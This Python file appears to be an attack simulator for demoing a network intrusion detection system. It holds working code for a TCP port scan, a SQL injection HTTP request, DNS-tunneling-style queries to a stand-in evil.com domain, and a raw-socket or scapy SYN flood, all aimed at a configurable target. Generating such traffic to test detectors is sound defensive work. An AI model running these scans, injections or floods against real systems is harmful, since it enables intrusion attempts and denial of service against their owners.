# demo/attack_simulator.py
"""
Live attack simulator - for live demo with a running NIDS.

Windows notes:
  - port_scan, sqli, dns_tunneling work via normal sockets (no admin needed
    if you're allowed to send to the target).
  - syn_flood requires raw socket (Linux) or scapy + Npcap (Windows, admin).
    On Windows without scapy/admin, syn_flood is skipped.

Usage:
    # Terminal 1 - NIDS (admin PowerShell on Windows):
    python main.py --rules rules/demo.rules --dry-run

    # Terminal 2 - attack simulator (any PowerShell):
    python demo/attack_simulator.py --target 127.0.0.1
"""
import argparse
import socket
import struct
import time
import random
import sys


def _rand_src_port():
    return random.randint(40000, 60000)


# ---------------------------------------------------------------------------
# Port scan - TCP connect
# ---------------------------------------------------------------------------

def port_scan(target, ports=range(1, 25), delay=0.05):
    """TCP connect scan - triggers port_scan anomaly (many unique dst ports)."""
    print(f"[port_scan] {target} - {len(ports)} ports")
    for port in ports:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.1)
            s.connect_ex((target, port))
            s.close()
        except Exception:
            pass
        time.sleep(delay)


# ---------------------------------------------------------------------------
# SQL injection - HTTP request
# ---------------------------------------------------------------------------

def sqli_attack(target, target_port=80):
    """HTTP request with SQLi payload in URI."""
    print(f"[sqli] {target}:{target_port}")
    uri = "/search?q=1' OR 1=1"
    request = (
        f"GET {uri} HTTP/1.1\r\n"
        f"Host: {target}\r\n"
        f"User-Agent: demo-attack\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(1.0)
        s.connect((target, target_port))
        s.sendall(request)
        s.close()
    except Exception as e:
        print(f"  (connection failed: {e})")


# ---------------------------------------------------------------------------
# DNS tunneling - UDP DNS query with long qname
# ---------------------------------------------------------------------------

def _build_dns_query(name, qtype=1, txid=None):
    """Builds a DNS query packet."""
    if txid is None:
        txid = random.randint(0, 65535)
    header = struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0)
    qname = b""
    for label in name.split("."):
        qname += bytes([len(label)]) + label.encode()
    qname += b"\x00"
    tail = struct.pack("!HH", qtype, 1)
    return header + qname + tail


def dns_tunneling(target, count=10, delay=0.1):
    """DNS query with long qname (simulates tunneling)."""
    print(f"[dns_tunneling] {target} - {count} queries")
    for i in range(count):
        qname = "A" * 60 + f".{i}.evil.com"
        query = _build_dns_query(qname, qtype=16)  # TXT
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(0.5)
            s.sendto(query, (target, 53))
            s.close()
        except Exception:
            pass
        time.sleep(delay)


# ---------------------------------------------------------------------------
# SYN flood - platform-dependent
# ---------------------------------------------------------------------------

def syn_flood(target, target_port=80, count=100):
    """
    SYN flood.
    - Linux: raw socket (AF_INET, SOCK_RAW, IPPROTO_TCP).
    - Windows: scapy + Npcap (requires admin). Skipped if scapy is missing.
    """
    print(f"[syn_flood] {target}:{target_port} - {count} SYN packets")

    if sys.platform == "win32":
        _syn_flood_windows(target, target_port, count)
    else:
        _syn_flood_linux(target, target_port, count)


def _syn_flood_windows(target, target_port, count):
    """Windows: uses scapy + Npcap (needs admin)."""
    try:
        from scapy.all import IP, TCP, send
    except ImportError:
        print("  (skipped - need scapy + Npcap on Windows)")
        return

    try:
        for i in range(count):
            pkt = IP(dst=target) / TCP(
                sport=_rand_src_port(),
                dport=target_port,
                flags="S",
                seq=i * 1000,
            )
            send(pkt, verbose=False)
    except PermissionError:
        print("  (skipped - run as Administrator)")
    except Exception as e:
        print(f"  (syn_flood failed: {e})")


def _syn_flood_linux(target, target_port, count):
    """Linux: raw socket (needs root)."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    except PermissionError:
        print("  (skipped - need root / CAP_NET_RAW)")
        return

    src_ip = _get_own_ip()
    for i in range(count):
        packet = _build_syn_packet(
            src_ip, target, _rand_src_port(), target_port, seq=i * 1000,
        )
        try:
            s.sendto(packet, (target, 0))
        except Exception:
            pass
        time.sleep(0.01)
    s.close()


def _get_own_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def _build_syn_packet(src_ip, dst_ip, src_port, dst_port, seq=0):
    """Raw IPv4 + TCP SYN packet (Linux)."""
    tcp = struct.pack(
        "!HHLLBBHHH",
        src_port, dst_port, seq, 0,
        (5 << 4), 0x02, 65535, 0, 0,
    )
    ip = struct.pack(
        "!BBHHHBBH4s4s",
        0x45, 0, 40, 0, 0, 64, 6, 0,
        socket.inet_aton(src_ip),
        socket.inet_aton(dst_ip),
    )
    return ip + tcp


# ---------------------------------------------------------------------------

def main():
    p = argparse.ArgumentParser(description="NIDS attack simulator")
    p.add_argument("--target", default="127.0.0.1",
                   help="Target IP (default: 127.0.0.1)")
    p.add_argument("--scenario", default="all",
                   choices=["all", "scan", "sqli", "dns", "syn_flood"],
                   help="Scenario to run (default: all)")
    p.add_argument("--count", type=int, default=20,
                   help="Number of attacks (for scan/dns/syn_flood)")
    args = p.parse_args()

    print(f"Attack simulator targeting {args.target}")
    print(f"Scenario: {args.scenario}")
    print(f"Platform: {sys.platform}\n")

    if args.scenario in ("all", "scan"):
        port_scan(args.target, ports=range(1, args.count + 1))
        time.sleep(1)

    if args.scenario in ("all", "sqli"):
        try:
            sqli_attack(args.target, target_port=80)
        except Exception as e:
            print(f"  (sqli failed: {e})")
        time.sleep(1)

    if args.scenario in ("all", "dns"):
        dns_tunneling(args.target, count=min(args.count, 10))
        time.sleep(1)

    if args.scenario in ("all", "syn_flood"):
        syn_flood(args.target, count=min(args.count * 5, 100))

    print("\nAttack simulation complete.")


if __name__ == "__main__":
    main()